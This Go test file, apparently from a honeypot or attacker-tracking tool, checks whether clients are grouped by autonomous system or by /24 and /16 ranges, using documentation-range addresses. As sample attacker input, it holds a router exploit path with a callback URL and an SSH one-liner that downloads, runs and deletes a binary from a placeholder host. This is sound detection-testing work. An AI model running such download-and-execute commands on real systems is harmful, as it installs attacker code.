package core

import (
	"net"
	"strings"
	"testing"
	"time"
)

// asnFixture is a small IP-to-ASN table of documentation ranges and AS numbers (RFC 5737, 3849 and
// 5398): 198.51.100.0/24 and 203.0.113.0/24 in one AS, two IPv6 /48s of 2001:db8::/32 in two
// others. No row holds 192.0.2.0/24.
const asnFixture = "198.51.100.0\t198.51.100.255\t64500\tZZ\tEXAMPLE-NET-A\n" +
	"203.0.113.0\t203.0.113.255\t64500\tZZ\tEXAMPLE-NET-A\n" +
	"2001:db8:1::\t2001:db8:1:ffff:ffff:ffff:ffff:ffff\t64501\tZZ\tEXAMPLE-NET-B\n" +
	"2001:db8:2::\t2001:db8:2:ffff:ffff:ffff:ffff:ffff\t64502\tZZ\tEXAMPLE-NET-C\n"

// TestClusterASScope: each AS-scoped rule (tpl from a request, tpl from an SSH exec one-liner, rdp
// with a rare cookie) links two clients within one AS when the feed has an AS table that holds both
// addresses, and within one IPv4 /16 or IPv6 /32 when it has no table or the table holds neither
// address. The rules scoped to one /24 (fp, ja4, ssh, rdp with a common cookie or one that names
// the world) do not widen with the table.
func TestClusterASScope(t *testing.T) {
	tab, err := parseASN(strings.NewReader(asnFixture))
	if err != nil || tab.Rows() != 4 {
		t.Fatalf("fixture: %v", err)
	}
	const target = "/cgi-bin/luci/;stok=/locale?form=country&cb=http://192.0.2.1:8080/x.sh"
	const oneLiner = "cd /tmp && wget -q http://192.0.2.1/bins/x86 -O .x && chmod 755 .x && ./.x ssh.exec; rm -f .x"
	const ja4 = "t13d1516h2_8daaf6152771_02713d6af862"
	// pair gives two clients of one rule, a then b, and reports whether b joined a's cluster.
	pair := func(withTable bool, step func(s *Server, ip string) *Adversary, a, b string) bool {
		tr, _, clk := trackTracker(t)
		iocs, err := LoadIOCs("", nil)
		if err != nil {
			t.Fatal(err)
		}
		if withTable {
			iocs.ASN = tab
		}
		tr.IOC = iocs
		s := &Server{T: tr}
		x := step(s, a)
		clk.add(time.Second)
		y := step(s, b)
		return viewOf(t, tr, y.ID).ClusterID == viewOf(t, tr, x.ID).ClusterID
	}
	resolve := func(s *Server, key string) *Adversary {
		a, _ := s.T.Resolve(nil, key)
		return a
	}
	asRules := map[string]func(s *Server, ip string) *Adversary{
		"tpl": func(s *Server, ip string) *Adversary {
			a := resolve(s, "ua:exploit|"+ip)
			s.tplSignal(a, ip, "POST", target, []byte("x=1"), 2)
			return a
		},
		"exec": func(s *Server, ip string) *Adversary {
			a := resolve(s, "ssh|"+ip)
			s.execSignal(a, net.JoinHostPort(ip, "40000"), oneLiner)
			return a
		},
		"rdp": func(s *Server, ip string) *Adversary {
			a := resolve(s, "rdp|"+ip)
			s.rdpSignal(a, ip, "scanbot", 3, ja4)
			return a
		},
	}
	for _, c := range []struct {
		why, a, b      string
		table, noTable bool
	}{
		{"one AS, two /16s", "198.51.100.7", "203.0.113.9", true, false},
		{"one AS and one /16", "198.51.100.7", "198.51.100.200", true, true},
		{"two ASes in one IPv6 /32", "2001:db8:1::7", "2001:db8:2::7", false, true},
		{"in no row: one /16", "192.0.2.10", "192.0.2.200", true, true},
		{"one in no row, one in an AS", "192.0.2.10", "198.51.100.7", false, false},
	} {
		for rule, step := range asRules {
			if got := pair(true, step, c.a, c.b); got != c.table {
				t.Errorf("%s, %s, with the table: joined %v", rule, c.why, got)
			}
			if got := pair(false, step, c.a, c.b); got != c.noTable {
				t.Errorf("%s, %s, without a table: joined %v", rule, c.why, got)
			}
		}
	}

	netRules := map[string]func(s *Server, ip string) *Adversary{
		"fp": func(s *Server, ip string) *Adversary { return resolve(s, "tls:"+ja4+"|ua:Bot/1.0|"+ip) },
		"ja4": func(s *Server, ip string) *Adversary {
			return resolve(s, "tls:"+ja4+"|ua:Bot/"+strings.ReplaceAll(ip, ".", "")+"|"+ip)
		},
		"ssh": func(s *Server, ip string) *Adversary {
			a := resolve(s, "ssh|"+ip)
			s.sshSignal(a, ip, "SSH-2.0-Go", "")
			return a
		},
		"rdp-common": func(s *Server, ip string) *Adversary {
			a := resolve(s, "rdp|"+ip)
			s.rdpSignal(a, ip, "Administr", 3, ja4)
			return a
		},
		"rdp-world": func(s *Server, ip string) *Adversary { // a cookie that names the world: many attackers learn it
			s.T.IOC.AddOwnUser("BWPAY")
			s.T.IOC.AddOwnUser(`BWPAY\adm_backup`)
			a := resolve(s, "rdp|"+ip)
			s.rdpSignal(a, ip, `BWPAY\adm`, 3, ja4)
			return a
		},
	}
	for rule, step := range netRules {
		if pair(true, step, "198.51.100.7", "203.0.113.9") {
			t.Errorf("%s joined two /24s of one AS", rule)
		}
		if !pair(true, step, "198.51.100.7", "198.51.100.99") {
			t.Errorf("%s did not join within one /24", rule)
		}
	}
}
